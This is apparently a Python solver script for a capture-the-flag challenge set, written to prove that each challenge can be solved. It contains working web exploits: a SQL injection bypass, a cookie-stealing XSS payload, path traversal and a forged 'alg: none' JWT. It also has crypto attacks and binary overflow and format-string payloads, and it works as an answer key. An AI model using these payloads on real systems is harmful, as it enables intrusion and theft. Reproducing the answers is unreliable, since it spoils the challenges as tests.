"""SPOILERS: solves each challenge, to prove that it can be solved."""

import base64
import io
import json
import random
import re
import struct
import time
import urllib.parse
import urllib.request
import zipfile
import zlib


class Site:
    """An instance, reached by address; host selects it when behind Traefik."""

    def __init__(self, url: str, host: str | None = None) -> None:
        self.url, self.headers = url, {"Host": host} if host else {}

    def send(self, path: str, data: bytes | None = None, **headers: str) -> bytes:
        request = urllib.request.Request(self.url + path, data, self.headers | headers)
        with urllib.request.urlopen(request, timeout=10) as response:
            return response.read()

    def open(self, path: str = "/", /, **form: str) -> str:
        return self.send(path, urllib.parse.urlencode(form).encode() if form else None).decode()


def find_flag(text: str) -> str | None:
    match = re.search(r"CTF\{[0-9a-f]+\}", text)
    return match and match.group()


def web_sqli(site: Site) -> str | None:
    return find_flag(site.open(username="admin' -- ", password="x"))


def web_xss(site: Site) -> str | None:
    script = (
        "<script>fetch('/guestbook',{method:'POST',"
        "body:'message='+encodeURIComponent(document.cookie)})</script>"
    )
    site.open("/report", path="/?q=" + urllib.parse.quote(script))
    for _ in range(20):
        time.sleep(0.5)
        if flag := find_flag(site.open("/guestbook")):
            return flag
    return None


def crypto_basic(site: Site) -> str | None:
    ciphertext = bytes.fromhex(re.search(r'"ciphertext">([0-9a-f]+)<', site.open()).group(1))
    key = bytes(c ^ p for c, p in zip(ciphertext, b"Dear "))
    return find_flag(bytes(c ^ key[i % 5] for i, c in enumerate(ciphertext)).decode())


def web_traversal(site: Site) -> str | None:
    return find_flag(site.open("/view?file=....//flag.txt"))


def web_jwt(site: Site) -> str | None:
    def part(claims: dict) -> str:
        return base64.urlsafe_b64encode(json.dumps(claims).encode()).rstrip(b"=").decode()

    token = f"{part({'alg': 'none'})}.{part({'role': 'admin'})}."
    return find_flag(site.send("/", Cookie=f"pass={token}").decode())


def crypto_rsa(site: Site) -> str | None:
    c = int(re.search(r"c = (\d+)", site.open()).group(1))
    low, high = 0, 1 << 400
    while low < high:  # integer cube root
        middle = (low + high) // 2
        low, high = (middle + 1, high) if middle**3 < c else (low, middle)
    return find_flag(low.to_bytes(51, "big").decode("latin-1"))


def crypto_seed(site: Site) -> str | None:
    ciphertext = bytes.fromhex(re.search(r'"ciphertext">([0-9a-f]+)<', site.open()).group(1))
    for seed in range(1773446400, 1773446400 + 86400):
        key = random.Random(seed).randbytes(len(ciphertext))
        if bytes(a ^ b for a, b in zip(ciphertext[:4], key)) == b"CTF{":
            return find_flag(bytes(a ^ b for a, b in zip(ciphertext, key)).decode("latin-1"))
    return None


def crypto_ecb(site: Site) -> str | None:
    known, alphabet = b"", b"CTF{}0123456789abcdef"
    while not known.endswith(b"}"):
        # Every candidate for the next byte in its own block, then the real one.
        window = (b"A" * 15 + known)[-15:]
        guesses = b"".join(window + bytes([c]) for c in alphabet)
        data = guesses + b"A" * (15 - len(known) % 16)
        result = bytes.fromhex(site.open(f"/encrypt?data={data.hex()}"))
        blocks = [result[i : i + 16] for i in range(0, len(result), 16)]
        target = blocks[len(alphabet) + len(known) // 16]
        known += bytes([alphabet[blocks.index(target)]])
    return find_flag(known.decode())


def osint_robots(site: Site) -> str | None:
    folder = re.search(r"Disallow: (\S+)", site.open("/robots.txt")).group(1)
    page = re.search(r'href="([^"]+)"', site.open(folder)).group(1)
    return find_flag(site.open(page))


def osint_profile(site: Site) -> str | None:
    return find_flag(site.open("/recover", dog="Biscuit", town="Bergen", year="1995"))


def osint_geo(site: Site) -> str | None:
    assert b"eXIf" in site.send("/holiday.png")  # coordinates: 35.2964 N, 10.7069 E
    return find_flag(site.open(town="El Jem"))


def osint_pivot(site: Site) -> str | None:
    host = re.search(r"staging-\w+[\w.-]+", site.open("/certs?q=larkspur-labs.example")).group()
    code = re.search(r"-STAGING_ACCESS_CODE=(\S+)", site.open("/code?commit=b70d2f5")).group(1)
    return find_flag(site.open(f"/browse?host={host}&code={code}"))


def unzip_from(data: bytes) -> str | None:
    """Carves the ZIP archive hidden in a file."""
    start, end = data.index(b"PK\3\4"), data.index(b"PK\5\6") + 22
    with zipfile.ZipFile(io.BytesIO(data[start:end])) as archive:
        return find_flag(archive.read("secret.txt").decode())


def forensics_polyglot(site: Site) -> str | None:
    return unzip_from(site.send("/sunset.png"))


def forensics_disk(site: Site) -> str | None:
    return unzip_from(site.send("/floppy.img"))


def forensics_pcap(site: Site) -> str | None:
    login = re.search(rb"Authorization: Basic (\S+)", site.send("/office.pcap")).group(1)
    return find_flag(base64.b64decode(login).decode())


def forensics_lsb(site: Site) -> str | None:
    image = site.send("/postcard.png")
    at = image.index(b"IDAT")
    rows = zlib.decompress(image[at + 4 : at + 4 + int.from_bytes(image[at - 4 : at], "big")])
    bits = [byte & 1 for byte in rows[1:401]]  # the first byte is the row's filter
    data = bytes(int("".join(map(str, bits[i : i + 8])), 2) for i in range(0, 400, 8))
    return find_flag(data.decode("latin-1"))


def symbol(elf: bytes, name: bytes) -> int:
    """Address of a function in a 64-bit program."""
    offset = struct.unpack_from("<Q", elf, 0x28)[0]
    count = struct.unpack_from("<H", elf, 0x3C)[0]
    # Fields used: 1 = type, 4 = offset, 5 = size, 6 = linked section
    sections = [struct.unpack_from("<IIQQQQIIQQ", elf, offset + 64 * i) for i in range(count)]
    table = next(s for s in sections if s[1] == 2)
    names = sections[table[6]][4]
    for at in range(table[4], table[4] + table[5], 24):
        label, _, _, _, address, _ = struct.unpack_from("<IBBHQQ", elf, at)
        if elf[names + label : names + label + len(name) + 1] == name + b"\0":
            return address
    raise LookupError(name)


def run_program(site: Site, payload: bytes) -> str:
    return site.send("/run", payload).decode("latin-1")


def pwn_overflow(site: Site) -> str | None:
    return find_flag(run_program(site, b"A" * 33))


def pwn_ret2win(site: Site) -> str | None:
    win = symbol(site.send("/ret2win"), b"win")
    return find_flag(run_program(site, b"A" * 72 + struct.pack("<Q", win)))


def pwn_format(site: Site) -> str | None:
    words = re.findall(r"0x[0-9a-f]+|\(nil\)", run_program(site, b"%p." * 50 + b"\n"))
    values = [0 if word == "(nil)" else int(word, 16) for word in words]
    return find_flag(b"".join(struct.pack("<Q", v) for v in values).decode("latin-1"))


def pwn_heap(site: Site) -> str | None:
    win = symbol(site.send("/heap"), b"win")
    payload = b"1\n2\n3\n" + b"A" * 24 + struct.pack("<Q", win) + b"4\n"
    return find_flag(run_program(site, payload))


def reverse_strings(site: Site) -> str | None:
    return find_flag(site.send("/nothing").decode("latin-1"))


def reverse_xor(site: Site) -> str | None:
    hidden, key = site.send("/lockedbox").split(b"LOCKDATA")[1][:37], b"\x4b\x1d\xa7\x32"
    return find_flag(bytes((c - i & 0xFF) ^ key[i % 4] for i, c in enumerate(hidden)).decode())


def reverse_pyc(site: Site) -> str | None:
    hidden = site.send("/snake.pyc").split(struct.pack("<I", 37))[1][:37]
    return find_flag(bytes((c - i & 0xFF) ^ 0x5A for i, c in enumerate(hidden)).decode())


def reverse_vm(site: Site) -> str | None:
    program = site.send("/machine").split(b"TINYVM1:")[1][: 37 * 8]
    steps = [program[i : i + 8] for i in range(0, len(program), 8)]
    return find_flag(bytes((s[7] - s[5] & 0xFF) ^ s[3] for s in steps).decode())


SOLVERS = {
    "web-sqli": web_sqli,
    "web-xss": web_xss,
    "web-traversal": web_traversal,
    "web-jwt": web_jwt,
    "crypto-basic": crypto_basic,
    "crypto-rsa": crypto_rsa,
    "crypto-seed": crypto_seed,
    "crypto-ecb": crypto_ecb,
    "osint-robots": osint_robots,
    "osint-profile": osint_profile,
    "osint-geo": osint_geo,
    "osint-pivot": osint_pivot,
    "forensics-polyglot": forensics_polyglot,
    "forensics-pcap": forensics_pcap,
    "forensics-lsb": forensics_lsb,
    "forensics-disk": forensics_disk,
    "pwn-overflow": pwn_overflow,
    "pwn-ret2win": pwn_ret2win,
    "pwn-format": pwn_format,
    "pwn-heap": pwn_heap,
    "reverse-strings": reverse_strings,
    "reverse-pyc": reverse_pyc,
    "reverse-xor": reverse_xor,
    "reverse-vm": reverse_vm,
}
